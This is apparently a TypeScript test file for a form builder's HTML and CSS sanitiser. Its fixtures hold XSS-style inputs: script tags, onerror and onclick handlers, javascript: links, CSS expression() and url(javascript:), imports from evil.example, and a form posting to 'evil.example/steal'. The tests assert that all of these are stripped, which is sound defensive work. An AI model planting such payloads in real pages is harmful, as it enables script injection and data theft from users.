// Studio forms published as real forms (src/lib/studio/page.ts): the page is cleaned (nothing runs code, posts away,
// or loads a picture other than the logo), its questions become the form's fields, the after-send becomes the
// form's booking with routes, and the checker keeps it all.

import assert from "node:assert/strict";
import { test } from "node:test";
import { checkForm, type Form } from "../src/lib/forms/schema.ts";
import { questionHtml } from "../src/lib/studio/builder.ts";
import { cleanPage, cleanPageCss, pageForm } from "../src/lib/studio/page.ts";

const HTML = `<div class="page" id="page"><img data-cl-logo alt="Logo" class="logo" src="https://evil.example/x.png" onerror="alert(1)">
<script>alert(1)</script><iframe src="https://evil.example"></iframe>
<form id="f" action="https://evil.example/steal"><section data-cl-step id="s1">
<label for="nm">Your name</label><input id="nm" name="name" data-cl-save="first_name" required>
<label for="em">Work email</label><input id="em" type="email" name="email" data-cl-save="email" required>
<p>Team size</p>
<label class="choice"><input type="radio" name="size" value="1-10" required> Just us</label>
<label class="choice"><input type="radio" name="size" value="51-200"> 51 to 200</label>
<div data-cl-show-if="size == '51-200'"><label>Budget<input name="budget" type="number" required></label></div>
<label>Role<select name="role"><option value="">Single choice</option><option value="cto">CTO</option><option>Founder</option></select></label>
<label><input type="checkbox" name="news"> Send me news</label>
<label><input type="checkbox" name="tools" value="hubspot"> HubSpot</label><label><input type="checkbox" name="tools" value="salesforce"> Salesforce</label>
<a href="javascript:alert(1)">bad</a><a href="https://ok.example/terms">Terms</a>
<button data-cl-next onclick="x()">Next</button><button type="submit">Send</button></section>
<section data-cl-thanks hidden><div data-cl-book id="book"></div></section></form></div>`;

test("the page is cleaned: no scripts, frames, handlers, outside posts or images but the logo", () => {
  const { html } = cleanPage(HTML);
  assert.ok(!/<script|<iframe|onerror|onclick|javascript:|action=|evil\.example/i.test(html), html);
  assert.ok(/<img data-cl-logo alt="Logo" class="logo">/.test(html));
  assert.ok(html.includes('<form id="f" novalidate>'));
  assert.ok(html.includes('data-cl-show-if="size == &#39;51-200&#39;"') || html.includes(`data-cl-show-if="size == '51-200'"`));
  assert.ok(html.includes('href="https://ok.example/terms"'));
  assert.ok(html.includes('<button data-cl-next type="button">Next</button>'));
});

test("questions are read with their labels, options and contact fields", () => {
  const { questions } = cleanPage(HTML);
  const by = Object.fromEntries(questions.map((q) => [q.name, q]));
  assert.deepEqual(Object.keys(by), ["name", "email", "size", "budget", "role", "news", "tools"]);
  assert.equal(by.name!.label, "Your name");
  assert.equal(by.name!.save, "first_name");
  assert.equal(by.email!.type, "email");
  assert.deepEqual(by.size!.options, [{ value: "1-10", label: "Just us" }, { value: "51-200", label: "51 to 200" }]);
  assert.equal(by.size!.required, true);
  // Under a show-if: the server doesn't run the page's conditions, so it's never required there.
  assert.equal(by.budget!.required, false);
  assert.equal(by.budget!.label, "Budget");
  // The empty "Pick one" is a placeholder, not an answer.
  assert.deepEqual(by.role!.options.map((o) => o.value), ["cto", "Founder"]);
  assert.equal(by.news!.type, "checkbox");
  assert.equal(by.tools!.type, "multi");
});

test("the page publishes as a form the checker keeps, ending on its thank-you", () => {
  const { form } = pageForm({ html: HTML, css: ".page{background:url(javascript:x)}", brand: "@import url('https://fonts.googleapis.com/css2?family=Nunito');@import url('https://evil.example/x.css');:root{--brand-primary:#58cc02}", after: { kind: "meeting", meeting: "11111111-1111-4111-8111-111111111111" } as never, title: "Book a demo" });
  const r = checkForm(form);
  assert.ok("form" in r, JSON.stringify("errors" in r ? r.errors : null));
  const f = (r as { form: Form }).form;
  const fields = f.steps[0]!.fields;
  assert.deepEqual(fields.map((x) => [x.key, x.type]), [["first_name", "text"], ["email", "email"], ["q.size", "choice"], ["q.budget", "number"], ["q.role", "dropdown"], ["q.news", "checkbox"], ["q.tools", "multi"]]);
  assert.ok(f.page);
  assert.equal(f.page!.ids.size, "size");
  assert.ok(f.page!.brand.includes("fonts.googleapis.com") && !f.page!.brand.includes("evil.example"));
  assert.ok(!f.page!.css.includes("javascript"));
  assert.equal((f.after as { schedule?: unknown }).schedule, undefined, "a meeting saved before Scheduling was removed is dropped");
  assert.equal(f.after.end.kind, "message");
});

test("a page with no email asks for none, and a page link is kept as the after-send", () => {
  const { form } = pageForm({ html: `<form><input name="mood" required><button type="submit">Go</button></form>`, css: "", brand: "", after: { kind: "page", url: "https://acme.com/thanks" } });
  const r = checkForm(form);
  assert.ok("form" in r);
  const f = (r as { form: Form }).form;
  assert.equal(f.emailOptional, true);
  assert.deepEqual(f.after.end, { kind: "redirect", url: "https://acme.com/thanks" });
});

test("css: closing tags, script urls and outside imports are refused; https fonts and images stay", () => {
  const css = cleanPageCss(`</style><script>x</script>.a{background:url(https://cdn.example/a.png)}.b{background:url(data:text/html,x)}.c{width:expression(alert(1))}@import "https://evil.example/a.css";@import url(https://fonts.googleapis.com/css2?family=Inter:wght@400;700);`);
  assert.ok(!css.includes("</"));
  assert.ok(css.includes("url(https://cdn.example/a.png)"));
  assert.ok(!css.includes("data:text/html"));
  assert.ok(!css.includes("expression("));
  assert.ok(!css.includes("evil.example"));
  assert.ok(css.includes("fonts.googleapis.com/css2?family=Inter:wght@400;700"));
});

test("a slider's step is never taken for a page of the form, on pages saved with the old name too", () => {
  const block = (step: string) => `<form><section data-cl-step id="s1"><div data-cl-field="range" data-cl-name="price" data-cl-label="Price" data-cl-min="0" data-cl-max="1000" ${step} id="price"></div><button type="submit">Send</button></section></form>`;
  for (const step of [`data-cl-step="50"`, `data-cl-every="50"`, `data-cl-step="100" data-cl-every="50"`, `data-cl-every="50" data-cl-step="100"`]) {
    const { html, questions } = cleanPage(block(step));
    assert.equal((html.match(/data-cl-step/g) ?? []).length, 1, step);
    assert.equal((html.match(/data-cl-every="50"/g) ?? []).length, 1, step);
    assert.equal(questions[0]!.block!.step, 50, step);
  }
  assert.doesNotMatch(questionHtml("range", "price"), /data-cl-step/);
});
